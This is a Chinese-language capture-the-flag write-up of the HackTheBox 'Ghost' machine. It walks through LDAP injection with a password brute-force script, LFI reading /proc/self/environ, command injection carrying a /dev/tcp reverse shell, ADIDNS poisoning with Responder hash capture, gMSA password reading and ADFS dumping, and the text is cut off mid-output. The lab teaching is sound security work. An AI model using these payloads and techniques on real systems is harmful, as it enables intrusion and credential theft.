---
title: Machine - Ghost
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/10/machine-ghost
published_at: '2025-10-06'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- HackTheBox
- LDAP Injection
- Bidirectional Trust
- Golden Tickets
- Golden SAML
summary: 老文新发…
license: 版权归原作者所有
content_hash: sha256:980f6ead1e4438b5dc277070892ca1c5fa464a08653fb082619c8c13bfdf148d
---

> **原文标题**：Machine - Ghost
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/10/machine-ghost>
> **发布日期**：2025-10-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

老文新发&mldr;

# Ghost

## 0x1 nmap

```
sudo nmap -T4 -A -v 10.129.52.121

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2024-07-16 17:09:59Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: ghost.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Subject Alternative Name: DNS:DC01.ghost.htb, DNS:ghost.htb
| Issuer: commonName=DC01.ghost.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-06-19T15:45:56
| Not valid after:  2124-06-19T15:55:55
| MD5:   5baa:c0a2:2d16:3ddf:29e3:d21c:154f:9aaa
|_SHA-1: d9d2:b4cd:cddf:b8a5:884b:a4b8:4648:ab24:4c78:54df
443/tcp  open  https?
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: ghost.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Subject Alternative Name: DNS:DC01.ghost.htb, DNS:ghost.htb
| Issuer: commonName=DC01.ghost.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-06-19T15:45:56
| Not valid after:  2124-06-19T15:55:55
| MD5:   5baa:c0a2:2d16:3ddf:29e3:d21c:154f:9aaa
|_SHA-1: d9d2:b4cd:cddf:b8a5:884b:a4b8:4648:ab24:4c78:54df
1433/tcp open  ms-sql-s      Microsoft SQL Server 2022 16.00.1000.00; RC0+
| ms-sql-info:
|   10.129.52.121:1433:
|     Version:
|       name: Microsoft SQL Server 2022 RC0+
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RC0
|       Post-SP patches applied: true
|_    TCP port: 1433
| ms-sql-ntlm-info:
|   10.129.52.121:1433:
|     Target_Name: GHOST
|     NetBIOS_Domain_Name: GHOST
|     NetBIOS_Computer_Name: DC01
|     DNS_Domain_Name: ghost.htb
|     DNS_Computer_Name: DC01.ghost.htb
|     DNS_Tree_Name: ghost.htb
|_    Product_Version: 10.0.20348
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Issuer: commonName=SSL_Self_Signed_Fallback
| Public Key type: rsa
| Public Key bits: 3072
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-07-16T09:15:53
| Not valid after:  2054-07-16T09:15:53
| MD5:   8af2:aa40:f879:bae9:2c52:f3c4:ba39:756c
|_SHA-1: 3231:c93c:bf1e:8073:b68f:1fa7:9e3d:6103:70d8:0578
|_ssl-date: 2024-07-16T17:13:25+00:00; +1s from scanner time.
2179/tcp open  vmrdp?
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: ghost.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Subject Alternative Name: DNS:DC01.ghost.htb, DNS:ghost.htb
| Issuer: commonName=DC01.ghost.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-06-19T15:45:56
| Not valid after:  2124-06-19T15:55:55
| MD5:   5baa:c0a2:2d16:3ddf:29e3:d21c:154f:9aaa
|_SHA-1: d9d2:b4cd:cddf:b8a5:884b:a4b8:4648:ab24:4c78:54df
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: ghost.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Subject Alternative Name: DNS:DC01.ghost.htb, DNS:ghost.htb
| Issuer: commonName=DC01.ghost.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-06-19T15:45:56
| Not valid after:  2124-06-19T15:55:55
| MD5:   5baa:c0a2:2d16:3ddf:29e3:d21c:154f:9aaa
|_SHA-1: d9d2:b4cd:cddf:b8a5:884b:a4b8:4648:ab24:4c78:54df
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2024-07-16T17:13:18+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Issuer: commonName=DC01.ghost.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-06-16T15:49:55
| Not valid after:  2024-12-16T15:49:55
| MD5:   7e9a:4e05:78e6:8e7a:ef13:1712:94cf:6279
|_SHA-1: a19b:426c:3d83:7ff2:b680:93f4:f574:843a:99d0:bb8a
| rdp-ntlm-info:
|   Target_Name: GHOST
|   NetBIOS_Domain_Name: GHOST
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: ghost.htb
|   DNS_Computer_Name: DC01.ghost.htb
|   DNS_Tree_Name: ghost.htb
|   Product_Version: 10.0.20348
|_  System_Time: 2024-07-16T17:12:30+00:00
8008/tcp open  http          nginx 1.18.0 (Ubuntu)
| http-robots.txt: 5 disallowed entries
|_/ghost/ /p/ /email/ /r/ /webmentions/receive/
|_http-title: Ghost
| http-methods:
|_  Supported Methods: POST GET HEAD OPTIONS
|_http-favicon: Unknown favicon MD5: A9C6DBDCDC3AE568F4E0DAD92149A0E3
|_http-generator: Ghost 5.78
|_http-server-header: nginx/1.18.0 (Ubuntu)
8443/tcp open  ssl/http      nginx 1.18.0 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
| ssl-cert: Subject: commonName=core.ghost.htb
| Subject Alternative Name: DNS:core.ghost.htb
| Issuer: commonName=core.ghost.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-06-18T15:14:02
| Not valid after:  2124-05-25T15:14:02
| MD5:   8e6a:b3f0:2883:ed74:dd49:2f75:7944:41e9
|_SHA-1: 507b:a1b1:afdb:d880:f67a:6d75:4b06:2b20:e969:96bc
|_http-server-header: nginx/1.18.0 (Ubuntu)
| tls-nextprotoneg:
|_  http/1.1
|_http-title: 400 The plain HTTP request was sent to HTTPS port
|_ssl-date: TLS randomness does not represent time
| tls-alpn:
|_  http/1.1
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022 (88%)
Aggressive OS guesses: Microsoft Windows Server 2022 (88%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 0.001 days (since Wed Jul 17 01:12:08 2024)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=258 (Good luck!)
IP ID Sequence Generation: Randomized
Service Info: Host: DC01; OSs: Windows, Linux; CPE: cpe:/o:microsoft:windows, cpe:/o:linux:linux_kernel

Host script results:
| smb2-time:
|   date: 2024-07-16T17:12:30
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required

TRACEROUTE (using port 3389/tcp)
HOP RTT       ADDRESS
1   848.21 ms 10.10.16.1
2   848.32 ms ghost.htb (10.129.52.121)
```

发现开了很多个端口,都一个一个进去看看,SMB 枚举也得不到什么信息

## 0x2 Ghost Core-8443

![image.png](./images/01.webp)

说要发到 https 的,那就改成 https 的

![image.png](./images/02.webp)

然后点击 `Login using AD Federation` 之后跳转到下面的页面

![image.png](./images/03.webp)

发现了一个 `federation.ghost.htb` 的域名,先把这个域名加入配置文件,也可能还有一些子域名

![image.png](./images/04.webp)

## 0x3 Ghost CMS-8008

直接访问 80 页面会返回 404,8008 端口是一个 `Ghost CMS`

![image.png](./images/05.webp)

但是没发现可以利用的漏洞,然后查看 nmap 的信息发现有 `robots.txt` 的文件

```
User-agent: *
Sitemap: http://ghost.htb/sitemap.xml
Disallow: /ghost/
Disallow: /p/
Disallow: /email/
Disallow: /r/
Disallow: /webmentions/receive/
```

前面想到可能有子域名,于是去爆破一下

```bash
ffuf -H "HOST :FUZZ.ghost.htb" -u "http://10.129.52.121" -w /usr/share/wordlists/n0kovo_subdomains/n0kovo_subdomains_tiny.txt

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.52.121
 :: Wordlist         : FUZZ: /usr/share/wordlists/n0kovo_subdomains/n0kovo_subdomains_tiny.txt
 :: Header           : Host: FUZZ.ghost.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500

intranet          [Status: 307, Size: 3968, Words: 52, Lines: 1, Duration: 449ms]
gitea             [Status: 200, Size: 13653, Words: 1050, Lines: 272, Duration: 270ms]
```

找到了两个子域名,于是加入配置文件

## 0x4 intranet.ghost.htb-8008

![image.png](./images/06.webp)

抓包发现参数名字有点可疑,发现可能就是 ldap 注入

<https://book.hacktricks.xyz/pentesting-web/ldap-injection>

![image.png](./images/07.webp)

在 ldap 注入中,两个 * 会返回 error

![image.png](./images/08.webp)

后面尝试账号密码都是* 后就进入了

![image.png](./images/09.webp)

```
Git迁移
我们目前正在将Gitea迁移到Bitbucket。
Gitea的域登录已被禁用。
您只能使用gitea_temp_principal帐户及其对应的内部网令牌作为密码登录。
出于安全原因，我们不能在这里发布密码，但是:
对于IT:向系统管理员询问密码。
对于系统管理员:在LDAP中查找该属性。您也可以通过登录内网来测试凭据。
```

告诉我们 gitea 和查找 LDAP 中的属性

![image.png](./images/10.webp)

发现有很多的用户,把他保存下来

![image.png](./images/11.webp)

然后到论坛查看

![image.png](./images/12.webp)

```
Hello all, I tried to connect to bitbucket.ghost.htb but it doesn't work. Any idea why? I have a script that checks the pipeline results and it works in Gitea, I tried adapting it to Bitbucket and it works locally but I can't test it on our servers
Author: justin.bradley
大家好，我试图连接到bitbucket.ghost.htb,但它不起作用。知道为什么吗?我有一个检查管道结果的脚本,它在Gitea中工作,我试着把它调整到Bitbucket上,它在本地工作,但我不能在我们的服务器上测试它
作者:justin.bradley
Replies:
kathryn.holland:
Hello Justin, the migration is not ready yet, so the DNS entry is not configured. It shouldn't take much longer, so you can keep running the script
你好，Justin，迁移还没有准备好，所以DNS条目还没有配置。它应该不会花费太长时间，所以您可以继续运行脚本
```

但这个子域名打开不了,后面的回复告诉我们后台有一个脚本在运行, `DNS Record` 正常用户是不会有权限,感觉有点像提权提示什么的(猜测)
但是发现 gitea 没有密码登录,我们在前面登录的时候用了 * 通配符其实就是 `(&(username=zzz)(password=a-z*))`,LDAP 搜索过滤器的默认行为是大小写不敏感的,所以其实就等于 a-z 的枚举

![image.png](./images/13.webp)

![image.png](./images/14.webp)

然后发现正确的密码的返回相应为 303,所以就用脚本探测,纯 burp 爆破很耗时间,最后选择 `gitea_temp_principal` 用户(另一个用户爆破不出来)

```python
import string
import requests
from pwn import log
from concurrent.futures import ThreadPoolExecutor, as_completed, wait, ALL_COMPLETED

url = 'http://intranet.ghost.htb:8008/login'
username = 'gitea_temp_principal'
all_chars = string.ascii_lowercase + string.digits
headers = {
    'Host': 'intranet.ghost.htb:8008',
    'Accept-Language': 'en-US,en;q=0.5',
    'Next-Router-State-Tree': '%5B%22%22%2C%7B%22children%22%3A%5B%22login%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%5D%7D%5D%7D%2Cnull%2Cnull%2Ctrue%5D',
    'Next-Action': 'c471eb076ccac91d6f828b671795550fd5925940',
    'Accept-Encoding': 'gzip, deflate, br',
    'Connection': 'keep-alive'
}

def judge(partial_password, char):
    current_password = f"{partial_password}{char}*"
    data = {
        '1_ldap-username': username,
        '1_ldap-secret': current_password,
        '0': '[{},"$K1"]'
    }
    response = requests.post(url, headers=headers, data=data)
    return response.status_code == 303, char

def brute():
    password = ""
    bar = log.progress("Bruteforcing password")
    while True:
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = {executor.submit(judge, password, char): char for char in all_chars}
            for future in as_completed(futures):
                success, char = future.result()
                if success:
                    password += char
                    bar.status(f"Current password: {password}*")
                    break
            else:
                return password

if __name__ == "__main__":
    final_password = brute()
    log.success(f"The final password is {final_password}")
    print(f"Password found: {final_password}")
```

![image.png](./images/15.webp)

得到密码 `szrr8kpc3z6onlqf`,用 `gitea_temp_principal:szrr8kpc3z6onlqf` ,去登录进去

![image.png](./images/16.webp)

发现有两个项目,分别是 blog 和 intranet

![image.png](./images/17.webp)

在描述中发现了 api 的 key

```
Our blog uses the Ghost CMS in a Docker container.
我们的博客在Docker容器中使用Ghost CMS。
We are planning on adding additional features to the blog.  One of them is a new connection to the intranet.  For example, some posts will be featured on our intranet, or URLs from posts will be scanned by the intranet.  However, this is still in development, so some features are behind an API key, shared between the intranet and the blog.  It is named DEV_INTRANET_KEY and it is stored as an environment variable.
我们正计划给这个博客增加更多的功能。其中之一是与内部网建立新的连接。例如，一些帖子将在我们的内部网上出现，或者来自帖子的url将被内部网扫描。然而，这仍在开发中，因此一些功能隐藏在API密钥后面，在内部网和博客之间共享。它被命名为DEV_INTRANET_KEY，并作为环境变量存储。
We modified a bit of the Ghost CMS source code to accomodate such new features.  One example is the posts-public.js file, which allows us to extract additional information about the posts.  In the future we should move the information to the database so that we don't accidentally lose data on container recreation.  Make sure to replace the file when running, or just use the provided Dockerfile.
我们修改了一些Ghost CMS源代码以适应这些新特性。一个例子是posts-public.js文件，它允许我们提取关于帖子的附加信息。将来我们应该将信息移到数据库中，这样就不会在重新创建容器时意外丢失数据。请确保在运行时替换该文件，或者只使用提供的Dockerfile。
Also, the public API in Ghost needs an API key.  We can write it here since it only allows access to public data: a5af628828958c976a3b6cc81a
另外，Ghost中的公共API需要一个API密钥。我们可以把它写在这里，因为它只允许访问公共数据:a5af628828958c976a3b6cc81a
```

告知了该 CMS 是在 docker 中运行的然后给了一个 api 的 key 和提醒去看 `posts-public.js` 文件,key 在内网和博客间共享那就是有 key 的话可以访问内网

```js
async query(frame) {
            const options = {
                ...frame.options,
                mongoTransformer: rejectPrivateFieldsTransformer
            };
            const posts = await postsService.browsePosts(options);
            const extra = frame.original.query?.extra;#约等于?extra=xxx
            if (extra) {
                const fs = require("fs");
                if (fs.existsSync(extra)) {
                    const fileContent = fs.readFileSync("/var/lib/ghost/extra/" + extra, { encoding: "utf8" });
                    posts.meta.extra = { [extra]: fileContent };
                }
            }
            return posts;
        }
```

审计后发现在 `extra` 参数处发现存在 LFI，因此我们可以使用 `../../../../../etc/passwd` 等 payload 遍历目录并读取目标目录 `/var/lib/ghost/extra/` 之外的文件。
于是查询 api 该如何使用,这是官方[文档](https://ghost.org/docs/content-api/),根据里面的实例可以写出下面的 payload 进行尝试

```bash
http://ghost.htb:8008/ghost/api/content/posts/?key=a5af628828958c976a3b6cc81a&extra=../../../../../etc/passwd

curl "http://ghost.htb:8008/ghost/api/content/posts/?&key=a5af628828958c976a3b6cc81a&extra=../../../../../../../../etc/passwd"
```

尝试完发现确实可以利用 LFI

![image.png](./images/18.webp)

然后在前文的简介中提示 `DEV_INTRANET_KEY` 是作为环境变量存储,那就查看 `/proc/self/environ` 的文件

```bash
http://ghost.htb:8008/ghost/api/content/posts/?key=a5af628828958c976a3b6cc81a&extra=../../../../../proc/self/environ

curl "http://ghost.htb:8008/ghost/api/content/posts/?&key=a5af628828958c976a3b6cc81a&extra=../../../../../../../../proc/self/environ" |jq
(用jq可以美化JSON数据输出,跟4xura师傅学的)

DEV_INTRANET_KEY=!@yqr!X2kxmQ.@Xe
```

![image.png](./images/19.webp)

于是查看另一个项目

![image.png](./images/20.webp)

```
We are adding new features to integrate the blog and the intranet. See the blog repo for more details.
我们正在添加新功能来整合博客和内部网。有关更多细节，请参阅博客repo。
Until development is done, we will expose the dev API at http://intranet.ghost.htb/api-dev.
在开发完成之前，我们将在http://intranet.ghost.htb/api-dev公开开发API。
```

上文提到扫描功能正在开发中,于是到 `intranet/backend/src/api/dev` 路径下查看 scan.rs 文件

```rust
use std::process::Command;

use rocket::serde::json::Json;
use rocket::serde::Serialize;
use serde::Deserialize;

use crate::api::dev::DevGuard;

#[derive(Deserialize)]
pub struct ScanRequest {
    url: String,
}

#[derive(Serialize)]
pub struct ScanResponse {
    is_safe: bool,
    // remove the following once the route is stable
    temp_command_success: bool,
    temp_command_stdout: String,
    temp_command_stderr: String,
}

// Scans an url inside a blog post
// This will be called by the blog to ensure all URLs in posts are safe
#[post("/scan", format = "json", data = "<data>")],只能用POST方法对/scan路由请求
pub fn scan(_guard: DevGuard, data: Json<ScanRequest>) -> Json<ScanResponse> {
    // currently intranet_url_check is not implemented,
    // but the route exists for future compatibility with the blog
    let result = Command::new("bash")
        .arg("-c")
        .arg(format!("intranet_url_check {}", data.url))
        .output();

    match result {
        Ok(output) => {
            Json(ScanResponse {
                is_safe: true,
                temp_command_success: true,
                temp_command_stdout: String::from_utf8(output.stdout).unwrap_or("".to_string()),
                temp_command_stderr: String::from_utf8(output.stderr).unwrap_or("".to_string()),
            })
        }
        Err(_) => Json(ScanResponse {
            is_safe: true,
            temp_command_success: false,
            temp_command_stdout: "".to_string(),
            temp_command_stderr: "".to_string(),
        })
    }
}
```

上面代码中使用 `format!` 将传入的 URL 直接插入命令行就导致存在了 RCE 的可能,就类似于 `bash -c xxx` 类型的 shell 命令,然后还有个 dev.rs 文件里面写了限制

```rust
use rocket::http::Status;
use rocket::Request;
use rocket::request::{FromRequest, Outcome};

pub(crate) mod scan;

pub struct DevGuard;

#[rocket::async_trait]
impl<'r> FromRequest<'r> for DevGuard {
    type Error = ();

    async fn from_request(request: &'r Request<'_>) -> Outcome<Self, Self::Error> {
        let key = request.headers().get_one("X-DEV-INTRANET-KEY");
        match key {
            Some(key) => {
                if key == std::env::var("DEV_INTRANET_KEY").unwrap() {
                    Outcome::Success(DevGuard {})
                } else {
                    Outcome::Error((Status::Unauthorized, ()))
                }
            },
            None => Outcome::Error((Status::Unauthorized, ()))
        }
    }
}
```

就是要对 http 头里面的 `X-DEV-INTRANET-KEY` 值得内容判断是不是等于前面环境变量里的值
于是 payload 如下

```bash
curl -X POST http://intranet.ghost.htb:8008/api-dev/scan -H 'X-DEV-INTRANET-KEY: !@yqr!X2kxmQ.@Xe' -H 'Content-Type: application/json' -d '{"url":"https://4xura.com; whoami"}' | jq

curl -X POST http://intranet.ghost.htb:8008/api-dev/scan -H 'X-DEV-INTRANET-KEY: !@yqr!X2kxmQ.@Xe' -H 'Content-Type: application/json' -d '{"url":"https://z3n1th.com; sh -i >& /dev/tcp/10.10.16.19/9999 0>&1"}' | jq
```

![image.png](./images/21.webp)

尝试完发现好像没有 bash 最后用 sh 命令反弹 shell

## 0x5 Shell as Ghost intranet

![image.png](./images/22.webp)

发现是在 docker 容器里面,我们是 root 用户就可以枚举所有的文件

```bash
# cat docker-entrypoint.sh
#!/bin/bash

mkdir /root/.ssh
mkdir /root/.ssh/controlmaster
printf 'Host *\n  ControlMaster auto\n  ControlPath ~/.ssh/controlmaster/%%r@%%h:%%p\n  ControlPersist yes' > /root/.ssh/config
sshpass -p 'uxLmt*udNc6t3HrF' ssh -o "StrictHostKeyChecking no" [email protected]@dev-workstation exit

exec /app/ghost_intranet

florence.ramirez:uxLmt*udNc6t3HrF
```

可以发现一个 `florence.ramirez` 用户的 ssh 的 key,然后再枚举一下环境变量

```bash
# env
DATABASE_URL=./database.sqlite
ROCKET_ADDRESS=0.0.0.0
HOSTNAME=621de11273cb
SHLVL=1
HOME=/root
OLDPWD=/app
LDAP_HOST=ldap://windows-host:389
DEV_INTRANET_KEY=!@yqr!X2kxmQ.@Xe
_=docker-entrypoint.sh
RUSTUP_HOME=/usr/local/rustup
LDAP_BIND_DN=CN=Intranet Principal,CN=Users,DC=ghost,DC=htb
PATH=/usr/local/cargo/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
JWT_SECRET=*xopkAGbLyg9bK_A
RUST_VERSION=1.79.0
PWD=/
LDAP_BIND_PASSWORD=He!KA9oKVT3rL99j
CARGO_HOME=/usr/local/cargo
```

发现 `LDAP_BIND_PASSWORD` ,然后尝试 ssh 连接到 `florence.ramirez` 用户但是没发现什么东西,于是用 `crackmapexec` 验证凭证

```bash
crackmapexec smb ghost.htb -u 'florence.ramirez' -p 'uxLmt*udNc6t3HrF'
SMB         ghost.htb       445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:ghost.htb) (signing:True) (SMBv1:False)
SMB         ghost.htb       445    DC01             [+] ghost.htb\florence.ramirez:uxLmt*udNc6t3HrF

crackmapexec smb ghost.htb -u user.txt -p 'He!KA9oKVT3rL99j'
SMB         ghost.htb       445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:ghost.htb) (signing:True) (SMBv1:False)
SMB         ghost.htb       445    DC01             [-] ghost.htb\kathryn.holland:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [-] ghost.htb\cassandra.shelton:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [-] ghost.htb\robert.steeves:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [-] ghost.htb\florence.ramirez:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [-] ghost.htb\justin.bradley:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [-] ghost.htb\arthur.boyd:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [-] ghost.htb\beth.clark:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [-] ghost.htb\charles.gray:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [-] ghost.htb\jason.taylor:He!KA9oKVT3rL99j STATUS_LOGON_FAILURE
SMB         ghost.htb       445    DC01             [+] ghost.htb\intranet_principal:He!KA9oKVT3rL99j

florence.ramirez:uxLmt*udNc6t3HrF
intranet_principal:He!KA9oKVT3rL99j
```

发现是域用户,于是用 `bloodhound.py` 收集信息

```bash
python bloodhound.py -u 'florence.ramirez' -p 'uxLmt*udNc6t3HrF' -d ghost.htb -ns 10.129.64.255
INFO: Found AD domain: ghost.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (dc01.ghost.htb:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: dc01.ghost.htb
INFO: Found 1 domains
INFO: Found 2 domains in the forest
INFO: Found 2 computers
INFO: Connecting to LDAP server: dc01.ghost.htb
INFO: Found 16 users
INFO: Found 57 groups
INFO: Found 1 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: linux-dev-ws01.ghost.htb
INFO: Querying computer: DC01.ghost.htb
WARNING: Could not resolve: linux-dev-ws01.ghost.htb: The resolution lifetime expired after 3.104 seconds: Server Do53:10.129.64.255@53 answered The DNS operation timed out.
INFO: Done in 00M 38S
```

发现有两个互相信任的域

![image.png](./images/23.webp)

![image.png](./images/24.webp)

![image.png](./images/25.webp)

`florence.ramirez` 和 `INTRANET_PRINCIPAL` 两个用户都属于 `[email protected]` 组和 `DOMAIN [email protected]` 组,属于 `DOMAIN [email protected]` -> `AUTHENTICATED [email protected]` -> `PRE-WINDOWS 2000 COMPATIBLE [email protected]`，两个用户有对域中所有用户和组的读取访问权限
后面发现没有什么可用的信息,前面提到了可能用 `DNS Record` 和 `justin.bradley` 用户

![image.png](./images/26.webp)

![image.png](./images/27.webp)

`justin.bradley` 该用户也是 `REMOTE MANAGEMENT [email protected]` 组可以进行远程登陆 ,然后根据前面提到的该用户不断使用脚本对 `bitbucket.ghost.htb` 子域进行访问,那如果我们能实现 DNS 劫持的话我们就能获得该用户的 `NTLM Hash` 或者 `Kerberos` 凭证,
`ADIDNS` 是 AD 中为 `DNS Record` 提供集成的存储和复制服务,于是就用域名解析欺骗攻击的思路添加一条 `DNS Record` 指向本地,然后本地启动监听(dnstool.py 工具[地址](https://github.com/dirkjanm/krbrelayx/blob/master/dnstool.py))

```bash
python dnstool.py  -u 'ghost\florence.ramirez' -p 'uxLmt*udNc6t3HrF' -a add -r "bitbucket.ghost.htb" -a add -d "10.10.16.19" -dns-ip 10.129.64.255 ghost.htb
[-] Connecting to host...
[-] Binding to host
[+] Bind OK
[-] Adding extra record
[+] LDAP operation completed successfully

sudo responder -I tun0 -w -d
```

![image.png](./images/28.webp)

```bash
[HTTP] NTLMv2 Client   : 10.129.64.255
[HTTP] NTLMv2 Username : ghost\justin.bradley
[HTTP] NTLMv2 Hash     : justin.bradley::ghost:0bffe2b763c28425:60722E57F91A62461AAC9152E2096982:01010000000000004CEE13D993DADA011F73AAF6F1ECCDED0000000002000800330054005300340001001E00570049004E002D005300530032004D003600310050004A00510039004C000400140033005400530034002E004C004F00430041004C0003003400570049004E002D005300530032004D003600310050004A00510039004C002E0033005400530034002E004C004F00430041004C000500140033005400530034002E004C004F00430041004C00080030003000000000000000000000000040000067A2A11E08C6E9E6EE54005051AD4D10C33C6776DF25420F491D4238C8AAAA030A001000000000000000000000000000000000000900300048005400540050002F006200690074006200750063006B00650074002E00670068006F00730074002E006800740062000000000000000000
[*] Skipping previously captured hash for ghost\justin.bradley
```

于是用 hashcat 进行爆破得到密码为 `Qwertyuiop1234$$`

![image.png](./images/29.webp)

正因为这个用户有远程登录的组,于是直接 `evil-winrm` 登录

## 0x6 Shell as justin.bradley

```bash
evil-winrm -i 10.129.64.255 -u justin.bradley -p 'Qwertyuiop1234$$'
```

![image.png](./images/30.webp)

根据前面的图中发现 `justin.bradley` 该用户对 `ADFS_GMSA$` 用户有 `ReadGMSAPassword` 的权限

![image.png](./images/31.webp)

于是读取密码

```
netexec ldap 10.129.140.155 -u justin.bradley -p 'Qwertyuiop1234$$' --gmsa
SMB         10.129.140.155  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:ghost.htb) (signing:True) (SMBv1:False)
LDAPS       10.129.140.155  636    DC01             [+] ghost.htb\justin.bradley:Qwertyuiop1234$$
LDAPS       10.129.140.155  636    DC01             [*] Getting GMSA Passwords
LDAPS       10.129.140.155  636    DC01             Account: adfs_gmsa$           NTLM: 4f4b81c5f6a9c1931310ece55a02a8d6
```

![image.png](./images/32.webp)

发现该用户 `adfs_gmsa$` 也是 `REMOTE MANAGEMENT [email protected]` 组成员,于是登录

## 0x7 Shell as adfs_gmsa$

```
evil-winrm -i 10.129.140.155  -u 'adfs_gmsa$' -H '4f4b81c5f6a9c1931310ece55a02a8d6'
```

看到该用户名字发现与 ADFS 有关,于是用 ADFSDump 进行一下信息收集

```powershell
    ___    ____  ___________ ____
   /   |  / __ \/ ____/ ___// __ \__  ______ ___  ____
  / /| | / / / / /_   \__ \/ / / / / / / __ `__ \/ __ \
 / ___ |/ /_/ / __/  ___/ / /_/ / /_/ / / / / / / /_/ /
/_/  |_/_____/_/    /____/_____/\__,_/_/ /_/ /_/ .___/
                                              /_/
Created by @doughsec

## Extracting Private Key from Active Directory Store
[-] Domain is
!!! Exception getting private key: System.Runtime.InteropServices.COMException (0x80005000): Unknown error (0x80005000)
   at System.DirectoryServices.DirectoryEntry.Bind(Boolean throwIfFail)
   at System.DirectoryServices.DirectoryEntry.Bind()
   at System.DirectoryServices.DirectoryEntry.get_AdsObject()
   at System.DirectoryServices.DirectorySearcher.FindAll(Boolean findMoreThanOne)
   at ADFSDump.ActiveDirectory.ADSearcher.GetPrivKey(Dictionary`2 arguments)
!!! Are you sure you are running as the AD FS service account?
## Reading Encrypted Signing Key from Database
[-] Encrypted Token Signing Key Begin
